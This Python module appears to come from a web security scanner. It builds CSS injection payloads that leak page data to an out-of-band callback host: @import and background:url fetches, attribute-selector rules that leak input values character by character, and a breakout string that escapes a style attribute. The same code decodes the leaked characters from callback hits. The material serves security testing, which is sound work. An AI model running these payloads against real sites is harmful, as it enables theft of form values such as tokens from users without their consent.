"""CSS injection as an out-of-band exfiltration channel.

CSS injection is not script execution, so a callback can never prove XSS. It
can prove that attacker-controlled CSS reached the page and caused a network
request, which is recorded as CALLBACK_OBSERVED (tier A), never CONFIRMED.

Two payload shapes are generated at scan time because they carry a per-scan
canary:

  Shape A  direct fetch:  ;background:url("<canary>/<leak>")
                          @import url("<canary>/<leak>");
  Shape B  attribute-selector exfil, leaks values of adjacent elements:
                          input[value^="a"]{background:url("<canary>/a")}

When no OOB provider is configured the payloads still fire against an inert
.invalid host and the finding is graded honestly as a candidate with an
explicit reason; it is never silently skipped and never upgraded.
"""
from __future__ import annotations

import secrets

import xf_csp

CSS_TOKEN_PREFIX = "c"
# Candidate characters for the attribute-selector chunk. Limited by
# --css-exfil-chars so a single stylesheet stays small.
SELECTOR_ALPHABET = "abcdefghijklmnopqrstuvwxyz0123456789"
INERT_HOST = "https://css-exfil.invalid"


def surface(ctx):
    """Return css_inline / css_block for a css context, else ''."""
    if not ctx or (ctx.get("context") or "") != "css":
        return ""
    if (ctx.get("tag") or "").lower() == "style" and not (ctx.get("attr") or ""):
        return "css_block"
    return "css_inline"


def _acquire(state):
    """Return (token, base_url, provider) reusing the blind provider stack."""
    ish = state.get("interactsh")
    if ish is not None and getattr(ish, "available", False):
        flag = ish.new_flag()
        return flag, ish.url_for(flag), "interactsh"
    collab = state.get("collab")
    if collab is not None:
        tok = collab.new_token(CSS_TOKEN_PREFIX)
        return tok, collab.url_for(tok), "collaborator"
    base = state.get("oob_base") or ""
    if base:
        tok = CSS_TOKEN_PREFIX + secrets.token_hex(6)
        return tok, base.rstrip("/") + "/" + tok, "external"
    return "", "", ""


def has_provider(state):
    const = state.get("collab")
    ish = state.get("interactsh")
    return bool(const) or bool(ish and getattr(ish, "available", False)) \
        or bool(state.get("oob_base"))


def _leak_url(base, token, char):
    return "%s/%s" % (base.rstrip("/"), char)


def payloads(surface_name, base, token, chars=8, selector_target=""):
    """Build (name, payload) pairs for one injection surface.

    `base` already contains the per-scan token; a trailing /<leak> is appended
    so the collaborator/interactsh hit decodes the leaked character.
    """
    out = []
    probe = _leak_url(base, token, "x")
    if surface_name == "css_block":
        out.append(("css:@import", '@import url("%s");' % probe))
        out.append(("css:bg", "body{background:url(\"%s\")}" % probe))
        if selector_target:
            out.append(("css:selector",
                        _selector_sheet(base, token, selector_target, chars)))
    else:  # css_inline (style="" attribute reflection)
        out.append(("css:bg-inline", ';background:url("%s")' % probe))
        out.append(("css:import-inline", ';@import url("%s");' % probe))
        if selector_target:
            # Inline reflection cannot host a rule by itself; attempt to close
            # the attribute and open a style block (harmless if it fails).
            out.append(("css:selector-inline",
                        '"></style><style>%s</style><x a="'
                        % _selector_sheet(base, token, selector_target, chars)))
    return out


def _selector_sheet(base, token, target, chars):
    chars = max(1, int(chars or 8))
    rules = []
    for ch in SELECTOR_ALPHABET[:chars]:
        rules.append('%s[value^="%s"]{background:url("%s")}'
                     % (target, ch, _leak_url(base, token, ch)))
    return "".join(rules)


def decode_chars(hits, token):
    """Extract leaked characters from collaborator/interactsh hits."""
    out = []
    for hit in hits or []:
        if not isinstance(hit, dict):
            continue
        blob = " ".join(str(hit.get(k) or "") for k in
                        ("path", "url", "full-id", "unique-id"))
        seg = ""
        if token and token in blob:
            seg = blob.split(token, 1)[1]
        if not seg:
            seg = blob.rstrip("/").rsplit("/", 1)[-1]
        seg = seg.strip("/ .")
        if seg and len(seg) <= 8 and seg not in out:
            out.append(seg)
    return "".join(out)


def deliver(point, opts, state, result, ctx, csp_info=None, send_fn=None,
            limiter=None, factory=None):
    """Fire CSS exfil payloads for one reflected css injection point."""
    surface_name = surface(ctx)
    if not surface_name:
        return None
    feasible = xf_csp.css_exfil_feasible(csp_info or state.get("csp") or {})
    provider = _acquire(state)
    token, base, provider_name = provider
    if not token:
        token = CSS_TOKEN_PREFIX + secrets.token_hex(6)
        base = "%s/%s" % (INERT_HOST, token)
        provider_name = "none"

    chars = max(1, int(getattr(opts, "css_exfil_chars", 8) or 8))
    target = str(getattr(opts, "css_selector_target", "") or "")
    gen = payloads(surface_name, base, token, chars, target)

    sent = []
    if send_fn is not None:
        for name, payload in gen:
            if not feasible.get("shape_a"):
                if name.startswith("css:@import") or name in (
                        "css:bg", "css:bg-inline", "css:import-inline"):
                    continue
            if not feasible.get("shape_b") and "selector" in name:
                continue
            try:
                resp = send_fn(factory, limiter, point, payload, opts,
                               count_block=False)
            except Exception:
                continue
            if not isinstance(resp, Exception):
                sent.append(name)

    info = {
        "surface": surface_name,
        "provider": provider_name,
        "token": token if provider_name != "none" else "",
        "chars": chars,
        "selector_target": target,
        "feasible": feasible,
        "vectors_sent": len(sent),
        "sent": sent,
        "hits": [],
        "chars_leaked": "",
        "callback_confirmed": False,
    }
    result["css_exfil"] = info

    reason = feasible.get("reason", "")
    if provider_name == "none":
        reason = ("no OOB provider configured; CSS exfil cannot be observed"
                  + ("; %s" % reason if reason else ""))
    cand = {
        "name": "css:%s" % surface_name,
        "status": "CANDIDATE",
        "context": "css",
        "confidence": 55 if feasible.get("feasible") else 30,
        "detail": "CSS injection at %s (shape A=%s, shape B=%s); %s" % (
            surface_name, bool(feasible.get("shape_a")),
            bool(feasible.get("shape_b")), reason),
        "css_exfil": True,
        "verification_reason": (
            "CSS injection candidate: %s" % (reason or "exfil not observed")),
    }
    if feasible.get("grade_cap"):
        cand["grade_cap"] = feasible["grade_cap"]
    result.setdefault("candidates", []).append(cand)
    result.setdefault("notes", []).append(
        "css exfil: %s vectors=%d provider=%s" % (
            surface_name, len(sent), provider_name))
    return info


def absorb(result, hits):
    """Upgrade a css_exfil record when a provider reports a callback."""
    info = result.get("css_exfil") or {}
    if not info or not hits:
        return False
    chars = decode_chars(hits, info.get("token") or "")
    info["hits"] = list(hits)
    info["chars_leaked"] = chars
    info["callback_confirmed"] = True
    for cand in result.get("candidates") or []:
        if not cand.get("css_exfil"):
            continue
        cand["status"] = "BLIND"
        cand["verification_reason"] = (
            "CSS exfil callback observed (provider=%s, chars=%s); proves the "
            "stylesheet was fetched, never browser-confirmed XSS" % (
                info.get("provider") or "oob", chars or "(none)"))
        cand.setdefault("callback_evidence", {
            "type": "css-exfil", "provider": info.get("provider"),
            "token": info.get("token"), "chars": chars,
            "hit_count": len(hits),
        })
    return True


def meta(results):
    vectors = hits = 0
    chars = []
    providers = set()
    for r in results or []:
        info = r.get("css_exfil") or {}
        if not info:
            continue
        vectors += int(info.get("vectors_sent") or 0)
        hits += len(info.get("hits") or [])
        if info.get("chars_leaked"):
            chars.append(info["chars_leaked"])
        if info.get("provider"):
            providers.add(info["provider"])
    return {
        "provider": (sorted(providers)[0] if len(providers) == 1
                     else (",".join(sorted(providers)) or "none")),
        "vectors_sent": vectors,
        "hits": hits,
        "chars_leaked": "".join(dict.fromkeys("".join(chars))),
    }
